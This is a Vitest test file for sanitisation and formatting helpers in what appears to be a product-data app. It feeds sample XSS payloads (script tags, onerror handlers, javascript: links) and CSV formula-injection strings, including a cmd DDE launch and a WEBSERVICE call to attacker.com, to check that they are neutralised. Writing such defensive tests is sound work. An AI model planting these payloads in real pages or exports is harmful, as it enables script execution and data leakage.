import { describe, it, expect } from "vitest";
import { sanitizeDisplayText, formatCurrency, formatNumber, formatPercent, sanitizeCsvCell, isInvalidOrGibberish } from "../../src/utils/sanitizeText";

describe("SanitizeText & Data Formatting Utilities", () => {
  it("should strip HTML tags, script vectors and decode common entities cleanly with DOMPurify", () => {
    const raw = "<b>Stainless Steel</b> <script>alert('XSS')</script><img src=x onerror=alert(1)> &amp; BPA-Free &quot;Eco&quot; Travel Mug &#39;Special&#39; Edition";
    const cleaned = sanitizeDisplayText(raw);
    expect(cleaned).toBe('Stainless Steel & BPA-Free "Eco" Travel Mug \'Special\' Edition');
  });

  it("should neutralize HTML entity-encoded script and event handler payloads without re-instantiating executable tags", () => {
    const encodedScript = "&lt;script&gt;alert('XSS_ENTITY')&lt;/script&gt; Stainless Steel Bottle";
    const encodedImg = "Organic Berberine &lt;img src=x onerror=alert(1)&gt;";
    const encodedLink = "&lt;a href=\"javascript:alert(1)\"&gt;Click Here&lt;/a&gt; Supplement";

    expect(sanitizeDisplayText(encodedScript)).toBe("Stainless Steel Bottle");
    expect(sanitizeDisplayText(encodedImg)).toBe("Organic Berberine");
    expect(sanitizeDisplayText(encodedLink)).toBe("Click Here Supplement");
  });

  it("should sanitize CSV cell values against spreadsheet formula injection", () => {
    expect(sanitizeCsvCell("=SUM(1,2)")).toBe('"\'=SUM(1,2)"');
    expect(sanitizeCsvCell("+100")).toBe('"\' +100"'.replace(" ", ""));
    expect(sanitizeCsvCell("-50")).toBe('"\' -50"'.replace(" ", ""));
    expect(sanitizeCsvCell("@SUM")).toBe('"\'@SUM"');
    expect(sanitizeCsvCell("\t=SUM(1,2)")).toBe('"\'=SUM(1,2)"');
    expect(sanitizeCsvCell("\r=SUM(1,2)")).toBe('"\'=SUM(1,2)"');
    expect(sanitizeCsvCell("|PIPE_FORMULA")).toBe('"\'|PIPE_FORMULA"');
    expect(sanitizeCsvCell("=cmd|' /C calc'!A0")).toBe('"\'=cmd|\' /C calc\'!A0"');
    expect(sanitizeCsvCell("=WEBSERVICE('http://attacker.com')")).toBe('"\'=WEBSERVICE(\'http://attacker.com\')"');
    expect(sanitizeCsvCell("   =cmd|' /C calc'!A0")).toBe('"\'   =cmd|\' /C calc\'!A0"');
    expect(sanitizeCsvCell("\x00\x1F=SUM(1,2)")).toBe('"\'=SUM(1,2)"');
    expect(sanitizeCsvCell('Normal "Title" Text')).toBe('"Normal ""Title"" Text"');
  });

  it("should handle null and undefined safely without throwing", () => {
    expect(sanitizeDisplayText(null)).toBe("");
    expect(sanitizeDisplayText(undefined)).toBe("");
    expect(formatCurrency(null)).toBe("N/A");
    expect(formatCurrency(undefined)).toBe("N/A");
    expect(formatNumber(null)).toBe("N/A");
    expect(formatPercent(null)).toBe("N/A");
  });

  it("should format currency and numbers with commas correctly", () => {
    expect(formatCurrency(49.99)).toBe("$49.99");
    expect(formatCurrency(0)).toBe("$0.00");
    expect(formatNumber(125000)).toBe("125,000");
    expect(formatPercent(42.5)).toBe("42.5%");
  });

  it("should detect gibberish and keyboard smashes correctly", () => {
    expect(isInvalidOrGibberish("asdfghjk keyboard smash")).toBe(true);
    expect(isInvalidOrGibberish("qwerty")).toBe(true);
    expect(isInvalidOrGibberish("bcdfghjklmnp")).toBe(true);
    expect(isInvalidOrGibberish("Stainless Steel Water Bottle")).toBe(false);
    expect(isInvalidOrGibberish("Electrolyte Powder Packets")).toBe(false);
  });
});
